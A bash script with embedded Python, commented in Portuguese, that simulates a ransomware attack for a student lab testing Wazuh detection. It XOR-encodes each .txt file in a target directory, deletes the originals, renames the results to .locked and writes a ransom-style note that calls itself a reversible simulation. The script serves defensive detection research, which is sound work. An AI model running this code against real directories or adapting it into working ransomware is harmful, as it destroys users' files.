#!/usr/bin/env bash
set -e
TARGET_DIR="$(cd "${1:-/root/dados_empresa}" && pwd)"
INTERVALO="${2:-0.5}"
MAXFILES="${3:-0}"
CHAVE="LAB"
echo ">> Simulando ataque de ransomware em: $TARGET_DIR (intervalo=${INTERVALO}s, maxfiles=${MAXFILES})"
ls -1 "$TARGET_DIR"/*.txt 2>/dev/null || { echo "nenhum .txt encontrado"; exit 0; }
python3 - "$TARGET_DIR" "$CHAVE" "$INTERVALO" "$MAXFILES" <<'PYEOF'
import sys, os, time, glob
target_dir, chave, intervalo, maxfiles = sys.argv[1], sys.argv[2], float(sys.argv[3]), int(sys.argv[4])
chave_b = chave.encode()
def xor(data: bytes) -> bytes:
    return bytes(b ^ chave_b[i % len(chave_b)] for i, b in enumerate(data))
arquivos = sorted(glob.glob(os.path.join(target_dir, "*.txt")))
arquivos = [a for a in arquivos if not a.endswith("LEIA-ME_PARA_RECUPERAR.txt")]
if maxfiles > 0:
    arquivos = arquivos[:maxfiles]
for caminho in arquivos:
    with open(caminho, "rb") as f:
        conteudo = f.read()
    novo_conteudo = xor(conteudo)
    novo_caminho = caminho + ".locked"
    with open(novo_caminho, "wb") as f:
        f.write(novo_conteudo)
    os.remove(caminho)
    print(f"   {os.path.basename(caminho)} -> {os.path.basename(novo_caminho)} ({len(novo_conteudo)} bytes)")
    time.sleep(intervalo)
nota = os.path.join(target_dir, "LEIA-ME_PARA_RECUPERAR.txt")
with open(nota, "w") as f:
    f.write(
        "SIMULACAO DE LABORATORIO (TCC II) - nenhum arquivo foi perdido de verdade.\n"
        "Os arquivos .locked foram alterados com XOR reversivel, chave fixa 'LAB',\n"
        "usada apenas para gerar o padrao de comportamento detectado pelo Wazuh.\n"
    )
print(f"   nota de resgate criada: {os.path.basename(nota)}")
PYEOF
echo ">> Simulacao concluida."
